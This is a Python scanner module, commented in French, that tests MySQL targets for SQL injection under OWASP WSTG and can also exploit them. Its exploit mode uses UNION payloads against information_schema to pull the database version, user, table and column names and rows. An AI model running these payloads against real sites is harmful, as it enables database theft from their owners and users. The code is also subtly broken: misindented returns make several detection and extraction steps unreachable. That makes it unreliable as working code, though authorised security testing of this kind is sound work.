# modules/inpv/inpv_05_mysql.py
"""
WSTG-INPV-05.2: Testing for SQL Injection (MySQL)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import time
from typing import List, Dict, Optional
from urllib.parse import urljoin, quote
import hashlib

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_05_MYSQL(BaseModule):
    """
    Module de test pour les injections SQL MySQL
    Détecte, exploite et extrait des données des bases MySQL
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "SQL Injection (MySQL)"
        self.wstg_id = "WSTG-INPV-05.2"
        self.description = "Test for SQL injection vulnerabilities in MySQL databases"

        # Payloads par technique
        self.payloads = {
        'error_based': load_payloads('sqli_mysql_error.txt'),
        'union_based': load_payloads('sqli_mysql_union.txt'),
        'blind_boolean': load_payloads('sqli_mysql_blind_boolean.txt'),
        'blind_time': load_payloads('sqli_mysql_blind_time.txt'),
        'stacked': load_payloads('sqli_mysql_stacked.txt'),
        'out_of_band': load_payloads('sqli_mysql_oob.txt')
        }

        # Informations extraites
        self.extracted_data = {
        'database': None,
        'version': None,
        'user': None,
        'tables': [],
        'columns': {},
        'data': {}
        }

        # Technique utilisée
        self.injection_type = None
        self.vulnerable_parameter = None

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections SQL
        """
        self.logger.info(f" Scan SQL Injection MySQL sur {self.target}")

        try:
            # 1. Trouver tous les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée trouvés")

            # 2. Tester chaque point avec différentes techniques
            for point in entry_points:
                await self._test_entry_point(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Extraction de données et confirmation
        """
        self.logger.info(f" Exploitation SQL Injection sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if not vuln.confirmed:
                # Essayer de confirmer et d'extraire des données
                success = await self._exploit_vulnerability(vuln)
                if success:
                    vuln.confirmed = True
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 9.8
                    vuln.extracted_data = self.extracted_data
                    vuln.manual_check = self._get_manual_verification(vuln)
                    confirmed.append(vuln)

                    return confirmed

    async def _extract_get_parameters(self) -> List[Dict]:
        params = []
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            for p in query.split('&'):
                if '=' in p:
                    name, value = p.split('=', 1)
                    params.append({'url': base, 'method': 'GET', 'parameter': name, 'original_value': value, 'type': 'url'})
        return params

    async def _extract_post_parameters(self) -> List[Dict]:
        params = []
        try:
            response, status, headers = await self.http.get(self.target)
            forms = self._extract_forms(response) if hasattr(self, '_extract_forms') else []
            for form in forms:
                for field in form.get('fields', []):
                    params.append({'url': form.get('action', self.target), 'method': 'POST', 'parameter': field.get('name',''), 'original_value': '', 'type': 'form'})
        except Exception:
            pass
        return params

    async def _extract_headers(self) -> List[Dict]:
        return []

    async def _extract_cookies(self) -> List[Dict]:
        try:
            _, _, headers = await self.http.get(self.target)
            cookies = []
            if 'set-cookie' in headers:
                for c in headers['set-cookie'].split(';'):
                    if '=' in c:
                        name, value = c.strip().split('=', 1)
                        cookies.append({'url': self.target, 'method': 'COOKIE', 'parameter': name.strip(), 'original_value': value.strip(), 'type': 'cookie'})
            return cookies
        except Exception:
            return []

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve tous les points d'entrée potentiels
        """
        entry_points = []

        # 1. Paramètres GET
        get_params = await self._extract_get_parameters()
        entry_points.extend(get_params)

        # 2. Paramètres POST
        post_params = await self._extract_post_parameters()
        entry_points.extend(post_params)

        # 3. En-têtes HTTP
        headers = await self._extract_headers()
        entry_points.extend(headers)

        # 4. Cookies
        cookies = await self._extract_cookies()
        entry_points.extend(cookies)

        return entry_points

    async def _test_entry_point(self, point: Dict):
        """
        Teste un point d'entrée avec toutes les techniques
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        # 1. Test basé sur les erreurs (rapide)
        if await self._test_error_based(url, param, method):
            self.logger.warning(f" [!] SQLi détectée (error-based) sur {param}")
            return

            # 2. Test union-based
            if await self._test_union_based(url, param, method):
                self.logger.warning(f" [!] SQLi détectée (union-based) sur {param}")
                return

                # 3. Test blind boolean
                if await self._test_blind_boolean(url, param, method):
                    self.logger.warning(f" [!] SQLi détectée (blind boolean) sur {param}")
                    return

                    # 4. Test blind time
                    if await self._test_blind_time(url, param, method):
                        self.logger.warning(f" [!] SQLi détectée (blind time) sur {param}")
                        return

    async def _test_error_based(self, url: str, param: str, method: str) -> bool:
        """
        Teste les injections basées sur les erreurs MySQL
        """
        error_patterns = [
        "mysql_fetch", "MySQL", "mysql_error", "mysqli_error",
        "You have an error in your SQL syntax", "Warning: mysql",
        "supplied argument is not a valid MySQL", "MySQLSyntaxErrorException",
        "com.mysql.jdbc", "Incorrect syntax near", "Unclosed quotation mark"
        ]

        for payload in self.payloads['error_based'][:10]:
            test_url = self._build_test_url(url, param, payload, method)

            try:
                response, status, headers = await self._make_request(test_url, method)

                for pattern in error_patterns:
                    if pattern.lower() in response.lower():
                        # Vulnérabilité trouvée
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="SQL Injection (Error Based)",
                        description=f"Parameter '{param}' is vulnerable to error-based SQL injection",
                        severity=Severity.CRITICAL,
                        cvss=9.0,
                        url=url,
                        parameter=param,
                        method=method,
                        payload=payload,
                        technique="error_based",
                        evidence=self._extract_error(response),
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-community/attacks/SQL_Injection",
                        "https://portswigger.net/web-security/sql-injection"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        self.injection_type = "error_based"
                        self.vulnerable_parameter = param
                        return True

            except Exception as e:
                continue

            return False

    async def _test_union_based(self, url: str, param: str, method: str) -> bool:
        """
        Teste les injections UNION-based
        """
        # Déterminer le nombre de colonnes
        column_count = await self._find_column_count(url, param, method)
        if column_count == 0:
            return False

            # Tester l'extraction de données
            test_payloads = [
            f"' UNION SELECT {','.join(['NULL']*column_count)} -- -",
            f"' UNION SELECT {','.join(['1']*column_count)} -- -",
            f"' UNION SELECT {','.join(['CONCAT(0x776F6D61,0x74657374)'] + ['NULL']*(column_count-1))} -- -"
            ]

            for payload in test_payloads:
                test_url = self._build_test_url(url, param, payload, method)

                try:
                    response, status, headers = await self._make_request(test_url, method)

                    # Chercher des signes d'exécution
                    if "womatest" in response.lower() or "1" * column_count in response:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="SQL Injection (Union Based)",
                        description=f"Parameter '{param}' is vulnerable to union-based SQL injection",
                        severity=Severity.CRITICAL,
                        cvss=9.5,
                        url=url,
                        parameter=param,
                        method=method,
                        payload=payload,
                        technique="union_based",
                        column_count=column_count,
                        evidence=response[:500],
                        solution=self._get_solution()
                        )
                        self.vulnerabilities.append(vuln)
                        self.injection_type = "union_based"
                        self.vulnerable_parameter = param
                        return True

                except Exception as e:
                    continue

                return False

    async def _test_blind_boolean(self, url: str, param: str, method: str) -> bool:
        """
        Teste les injections blind boolean
        """
        # Requête vraie
        true_payload = "' AND 1=1 -- -"
        true_url = self._build_test_url(url, param, true_payload, method)

        # Requête fausse
        false_payload = "' AND 1=2 -- -"
        false_url = self._build_test_url(url, param, false_payload, method)

        try:
            true_response, true_status, _ = await self._make_request(true_url, method)
            false_response, false_status, _ = await self._make_request(false_url, method)

            # Comparer les réponses
            if true_response != false_response and len(true_response) > 0:
                # Différence détectée, probablement vulnérable

                # Confirmer avec une autre condition
                test_payload = f"' AND (SELECT SUBSTRING(version(),1,1))='5' -- -"
                test_url = self._build_test_url(url, param, test_payload, method)
                test_response, _, _ = await self._make_request(test_url, method)

                if test_response == true_response or test_response == false_response:
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="SQL Injection (Blind Boolean)",
                    description=f"Parameter '{param}' is vulnerable to blind boolean SQL injection",
                    severity=Severity.CRITICAL,
                    cvss=9.2,
                    url=url,
                    parameter=param,
                    method=method,
                    technique="blind_boolean",
                    evidence=f"True: {len(true_response)} bytes, False: {len(false_response)} bytes",
                    solution=self._get_solution()
                    )
                    self.vulnerabilities.append(vuln)
                    self.injection_type = "blind_boolean"
                    self.vulnerable_parameter = param
                    return True

        except Exception as e:
            pass

        return False

    async def _test_blind_time(self, url: str, param: str, method: str) -> bool:
        """
        Teste les injections blind time-based
        """
        # Payload avec délai
        delay_payload = "' AND SLEEP(5) -- -"
        delay_url = self._build_test_url(url, param, delay_payload, method)

        # Payload sans délai
        normal_payload = "' AND 1=1 -- -"
        normal_url = self._build_test_url(url, param, normal_payload, method)

        try:
            # Mesurer le temps normal
            start_normal = time.time()
            await self._make_request(normal_url, method)
            normal_time = time.time() - start_normal

            # Mesurer le temps avec délai
            start_delay = time.time()
            await self._make_request(delay_url, method)
            delay_time = time.time() - start_delay

            # Si le délai est significativement plus long
            if delay_time > normal_time + 4:
                vuln = Vulnerability(
                id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                name="SQL Injection (Blind Time-based)",
                description=f"Parameter '{param}' is vulnerable to time-based blind SQL injection",
                severity=Severity.CRITICAL,
                cvss=9.2,
                url=url,
                parameter=param,
                method=method,
                technique="blind_time",
                evidence=f"Normal: {normal_time:.2f}s, Delay: {delay_time:.2f}s",
                solution=self._get_solution()
                )
                self.vulnerabilities.append(vuln)
                self.injection_type = "blind_time"
                self.vulnerable_parameter = param
                return True

        except Exception as e:
            pass

        return False

    async def _find_column_count(self, url: str, param: str, method: str) -> int:
        """
        Détermine le nombre de colonnes pour UNION-based
        """
        for i in range(1, 20):
            payload = f"' ORDER BY {i} -- -"
            test_url = self._build_test_url(url, param, payload, method)

            try:
                response, status, headers = await self._make_request(test_url, method)

                # Si erreur, le nombre de colonnes est i-1
                if "order by" in response.lower() or "unknown column" in response.lower():
                    return i - 1

            except:
                if i == 1:
                    return 0

                    return 0

    async def _exploit_vulnerability(self, vuln: Vulnerability) -> bool:
        """
        Exploite la vulnérabilité pour extraire des données
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        technique = vuln.technique

        try:
            # 1. Récupérer la version MySQL
            self.extracted_data['version'] = await self._extract_version(url, param, method, technique)

            # 2. Récupérer le nom de la base de données
            self.extracted_data['database'] = await self._extract_database(url, param, method, technique)

            # 3. Récupérer l'utilisateur
            self.extracted_data['user'] = await self._extract_user(url, param, method, technique)

            # 4. Lister les tables
            self.extracted_data['tables'] = await self._extract_tables(url, param, method, technique)

            # 5. Pour chaque table, lister les colonnes
            for table in self.extracted_data['tables'][:5]: # Limiter à 5 tables
                columns = await self._extract_columns(url, param, method, technique, table)
                self.extracted_data['columns'][table] = columns

                # 6. Extraire les données (premières lignes)
                data = await self._extract_data(url, param, method, technique, table, columns[:3])
                self.extracted_data['data'][table] = data

                return True

        except Exception as e:
            self.logger.error(f"Erreur lors de l'exploitation: {e}")
            return False

    async def _extract_version(self, url: str, param: str, method: str, technique: str) -> str:
        """Extrait la version MySQL"""
        if technique in ['error_based', 'union_based']:
            payload = "' UNION SELECT @@version -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            version_match = re.search(r'(\d+\.\d+\.\d+[^\s]*)', response)
            if version_match:
                return version_match.group(1)

                return "Non extraite"

    async def _extract_database(self, url: str, param: str, method: str, technique: str) -> str:
        """Extrait le nom de la base de données"""
        if technique in ['error_based', 'union_based']:
            payload = "' UNION SELECT DATABASE() -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            # Chercher dans la réponse
            words = response.split()
            for word in words:
                if len(word) > 2 and word.isalnum() and word not in ['null', 'NULL']:
                    return word

                    return "Non extraite"

    async def _extract_user(self, url: str, param: str, method: str, technique: str) -> str:
        """Extrait l'utilisateur MySQL"""
        if technique in ['error_based', 'union_based']:
            payload = "' UNION SELECT USER() -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            user_match = re.search(r'([a-zA-Z0-9_]+@[a-zA-Z0-9_]+)', response)
            if user_match:
                return user_match.group(1)

                return "Non extrait"

    async def _extract_tables(self, url: str, param: str, method: str, technique: str) -> List[str]:
        """Liste les tables de la base"""
        tables = []

        if technique in ['error_based', 'union_based']:
            payload = "' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 10 -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            # Extraire les noms de tables
            words = re.findall(r'[a-zA-Z_][a-zA-Z0-9_]{2,}', response)
            common_tables = ['users', 'admins', 'config', 'settings', 'posts']

            for word in words:
                if word.lower() in common_tables or len(word) > 3:
                    tables.append(word)

                    return list(set(tables))

    async def _extract_columns(self, url: str, param: str, method: str, technique: str, table: str) -> List[str]:
        """Liste les colonnes d'une table"""
        columns = []

        if technique in ['error_based', 'union_based']:
            payload = f"' UNION SELECT column_name FROM information_schema.columns WHERE table_name='{table}' LIMIT 10 -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            words = re.findall(r'[a-zA-Z_][a-zA-Z0-9_]{2,}', response)
            common_columns = ['id', 'username', 'password', 'email', 'name', 'role']

            for word in words:
                if word.lower() in common_columns or len(word) > 2:
                    columns.append(word)

                    return list(set(columns))

    async def _extract_data(self, url: str, param: str, method: str, technique: str,
    table: str, columns: List[str]) -> List[Dict]:
        """Extrait les données d'une table"""
        data = []

        if technique in ['error_based', 'union_based'] and columns:
            col_list = ','.join(columns)
            payload = f"' UNION SELECT {col_list} FROM {table} LIMIT 5 -- -"
            test_url = self._build_test_url(url, param, payload, method)
            response, _, _ = await self._make_request(test_url, method)

            # Parsing basique
            lines = response.split('\n')
            for line in lines[:5]:
                if len(line) > 10 and not 'error' in line.lower():
                    data.append({'raw': line[:100]})

                    return data

    def _build_test_url(self, base_url: str, param: str, payload: str, method: str) -> str:
        """Construit l'URL de test"""
        import urllib.parse

        encoded_payload = urllib.parse.quote(payload)

        if method.upper() == 'GET':
            separator = '&' if '?' in base_url else '?'
            return f"{base_url}{separator}{param}={encoded_payload}"
        else:
            return base_url

    async def _make_request(self, url: str, method: str, data: Dict = None):
        """Effectue une requête HTTP"""
        if method.upper() == 'GET':
            return await self.http.get(url)
        else:
            return await self.http.post(url, data=data)

    def _extract_error(self, response: str) -> str:
        """Extrait le message d'erreur SQL"""
        lines = response.split('\n')
        for line in lines:
            if 'mysql' in line.lower() or 'sql' in line.lower():
                return line.strip()[:200]
                return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle SQL Injection sur {vuln.parameter}",
        'command': "curl '" + self._build_test_url(vuln.url, vuln.parameter, "' OR '1'='1' -- ", vuln.method) + "'",
        'steps': [
        "1. Test basique: ' OR '1'='1' -- -",
        "2. Test UNION: ' UNION SELECT 1,2,3 -- -",
        "3. Test time-based: ' AND SLEEP(5) -- -",
        "4. Observer les différences de réponses",
        "5. Si des données apparaissent, la vulnérabilité est confirmée"
        ],
        'tools': [
        "sqlmap: sqlmap -u \"{vuln.url}?{vuln.parameter}=1\" --dbs",
        "Manual: Utiliser Burp Suite ou curl"
        ],
        'risk': "Un attaquant peut extraire toute la base de données",
        'impact': "Vol de données, contournement d'authentification, exécution de commandes"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections SQL:

        1. Requêtes paramétrées (Prepared Statements):
        - PHP (PDO): $stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
        - Python: cursor.execute("SELECT * FROM users WHERE id = %s", (id,))
        - Java: PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?");

        2. Validation des entrées:
        - Types stricts (int, float, etc.)
        - Liste blanche des caractères autorisés
        - Rejeter les caractères spéciaux SQL ('; -- #)

        3. Principe du moindre privilège:
        - Compte de base de données avec droits limités
        - Pas d'accès aux tables système

        4. Échappement (si prepared statements impossible):
        - mysqli_real_escape_string() en PHP
        - Mais prepared statements sont préférables

        5. WAF/Règles de détection:
        - Bloquer les patterns SQLi courants
        - Rate limiting sur les endpoints sensibles

        6. Tests réguliers:
        - Scanner automatique
        - Tests manuels sur les formulaires critiques
        """